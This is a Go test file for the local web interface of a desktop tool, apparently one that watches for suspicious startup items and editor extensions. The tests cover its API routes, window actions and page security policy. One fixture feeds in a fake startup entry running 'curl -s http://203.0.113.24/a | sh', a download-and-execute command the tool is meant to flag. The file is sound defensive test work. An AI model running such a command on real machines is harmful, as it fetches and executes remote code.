package page

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io/fs"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"testing"

	"github.com/ultradevx/oopsdex/app/internal/notice"
	"github.com/ultradevx/oopsdex/app/internal/settings"
	"github.com/ultradevx/oopsdex/app/internal/watch"
	files "github.com/ultradevx/oopsdex/handbook"
	"github.com/ultradevx/oopsdex/internal/guard"
	"github.com/ultradevx/oopsdex/internal/handbook"
)

type window struct{ did []string }

func (w *window) OpenFolder(program string) error {
	w.did = append(w.did, "folder "+filepath.Base(program))
	return errors.New("no file manager")
}
func (w *window) Zoom(by int) { w.did = append(w.did, fmt.Sprint("zoom ", by)) }
func (w *window) Close()      { w.did = append(w.did, "close") }
func (w *window) Quit()       { w.did = append(w.did, "quit") }

type startup struct{ on bool }

func (s *startup) On() bool              { return s.on }
func (s *startup) Set(on bool) error     { s.on = on; return nil }
func (s *startup) Mine(guard.Start) bool { return false }

func TestHandler(t *testing.T) {
	folder := t.TempDir()
	signs, err := handbook.LoadSigns(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	w := watch.New(watch.Options{
		Known: filepath.Join(folder, "guard.json"), Settings: settings.Open(filepath.Join(folder, "app.json")), Startup: &startup{},
		Computer: watch.Computer{
			Starts: func() ([]guard.Start, []string) {
				return []guard.Start{{Name: "Loader", Command: "/bin/sh -c 'curl -s http://203.0.113.24/a | sh'", Program: "/bin/sh", From: "a file"}}, nil
			},
			Connections: func() ([]guard.Connection, []string) { return nil, nil },
			Extensions: func() []guard.Extension {
				return []guard.Extension{{ID: "a.b", Version: "1", Editor: "Cursor", FromFile: true}}
			},
		},
		Signs:  signs,
		Notify: func(...notice.Notice) {}, Changed: func() {}, Visible: func() bool { return true }, Tray: func() bool { return true },
	})
	win := &window{}
	extra := http.HandlerFunc(func(rw http.ResponseWriter, _ *http.Request) { rw.Write([]byte("wails")) })
	h := Handler(w, win, extra)
	get := func(method, path string) (int, string, http.Header) {
		answer := httptest.NewRecorder()
		h.ServeHTTP(answer, httptest.NewRequest(method, path, nil))
		return answer.Code, answer.Body.String(), answer.Header()
	}
	view := func() (v watch.View) {
		t.Helper()
		_, body, _ := get("GET", "/api/view")
		if err := json.Unmarshal([]byte(body), &v); err != nil {
			t.Fatal(err)
		}
		return v
	}

	if code, body, head := get("GET", "/"); code != 200 || !strings.Contains(body, "Content-Security-Policy") || head.Get("X-Content-Type-Options") != "nosniff" {
		t.Errorf("the first page: %d %v", code, head)
	}
	for path, kind := range map[string]string{"/page.js": "text/javascript", "/page.css": "text/css", "/oopsie.svg": "image/svg+xml", "/fonts/rubik.woff2": "font/woff2"} {
		if code, _, head := get("GET", path); code != 200 || !strings.HasPrefix(head.Get("Content-Type"), kind) {
			t.Errorf("%s: %d %s", path, code, head.Get("Content-Type"))
		}
	}
	if _, body, _ := get("GET", "/wails/runtime.js"); body != "wails" {
		t.Error("Wails doesn't get its own files")
	}
	for _, path := range []string{"/api/other", "/api/know"} { // only POST changes something
		if code, _, _ := get("GET", path); code < 400 {
			t.Errorf("GET %s: %d", path, code)
		}
	}

	if !view().Ask {
		t.Error("it doesn't ask at the first start")
	}
	ended, end := context.WithCancel(t.Context())
	end()
	w.Run(ended) // only the first look
	v := view()
	if v.Top != watch.TopItem || !v.Ask || len(v.Items) != 1 {
		t.Fatalf("after the first look: %+v", v)
	}
	item := fmt.Sprint("?id=", v.Items[0].ID)
	get("POST", "/api/know"+item)
	if v = view(); v.Top != watch.TopAnswer || len(v.Items) > 0 || len(v.Known) != 1 {
		t.Errorf("after know: %+v", v)
	}
	get("POST", "/api/undo")
	if v = view(); v.Top != watch.TopItem || len(v.Known) > 0 {
		t.Errorf("after undo: %+v", v)
	}
	get("POST", "/api/know"+item)
	get("POST", "/api/next")
	if v = view(); v.Top != watch.TopAsk {
		t.Errorf("after next: %+v", v)
	}
	get("POST", "/api/extensions")
	if v = view(); len(v.Extensions) > 0 || len(v.Known) != 2 {
		t.Errorf("after the answer about the extensions: %+v", v)
	}
	for _, k := range v.Known {
		get("POST", fmt.Sprint("/api/back?id=", k.ID))
	}
	if v = view(); len(v.Extensions) != 1 || len(v.Known) > 0 {
		t.Errorf("after taking all back: %+v", v)
	}
	if code, _, _ := get("POST", "/api/hide?id=7"); code != http.StatusConflict {
		t.Errorf("it hides something that isn't there: %d", code)
	}
	get("POST", "/api/startup?on=true")
	if v := view(); v.Ask || !v.Startup {
		t.Errorf("after yes: %+v", v)
	}
	get("POST", "/api/stop")
	if !view().Stopped {
		t.Error("stop doesn't stop")
	}
	get("POST", "/api/start")
	if view().Stopped {
		t.Error("start doesn't start")
	}
	code, body, _ := get("POST", "/api/know?id=7")
	var problem watch.Problem
	if err := json.Unmarshal([]byte(body), &problem); err != nil || code != http.StatusConflict || !strings.Contains(problem.Says, "any more") {
		t.Errorf("an item that isn't there: %d %q", code, body)
	}
	if code, _, _ := get("POST", "/api/folder?id=7"); code != http.StatusConflict || len(win.did) > 0 {
		t.Errorf("the folder of an item that isn't there: %d, %q", code, win.did)
	}
	w.MayClose()
	get("POST", "/api/stay")
	if view().Closing {
		t.Error("stay doesn't stay")
	}
	get("POST", "/api/zoom?by=-1")
	get("POST", "/api/close")
	get("POST", "/api/quit")
	if strings.Join(win.did, " ") != "zoom -1 close quit" || !w.MayClose() {
		t.Errorf("the window did %q", win.did)
	}
}

// The policy forbids code and styles inside the page, and other addresses. A page that breaks it would
// only not work, without an error that somebody sees.
func TestPagesFollowPolicy(t *testing.T) {
	inside := regexp.MustCompile(`(?i)<style|\sstyle=|\son[a-z]+=|<script[^>]*>[^<]|javascript:|https?://|innerHTML|outerHTML|insertAdjacentHTML|document\.write|\beval\(`)
	err := fs.WalkDir(static, "static", func(name string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() || strings.HasPrefix(name, "static/fonts/") || strings.HasSuffix(name, ".svg") {
			return err
		}
		data, err := static.ReadFile(name)
		text := strings.ReplaceAll(string(data), `"http://www.w3.org/2000/svg"`, "") // a name, not an address
		if found := inside.FindString(text); found != "" {
			t.Errorf("%s has %q", name, found)
		}
		for _, m := range regexp.MustCompile(`(?:src|href)="([^"]+)"|url\(([^)]+)\)`).FindAllStringSubmatch(text, -1) {
			if _, err := fs.Stat(static, "static/"+m[1]+m[2]); err != nil {
				t.Errorf("%s needs a file that isn't there: %v", name, err)
			}
		}
		return err
	})
	if err != nil {
		t.Fatal(err)
	}
}

func TestOopsieIsTheLogo(t *testing.T) {
	logo, err := os.ReadFile("../../../docs/logo.svg")
	if err != nil {
		t.Fatal(err)
	}
	if oopsie, _ := static.ReadFile("static/oopsie.svg"); !bytes.Equal(oopsie, logo) {
		t.Error("static/oopsie.svg isn't docs/logo.svg any more")
	}
}
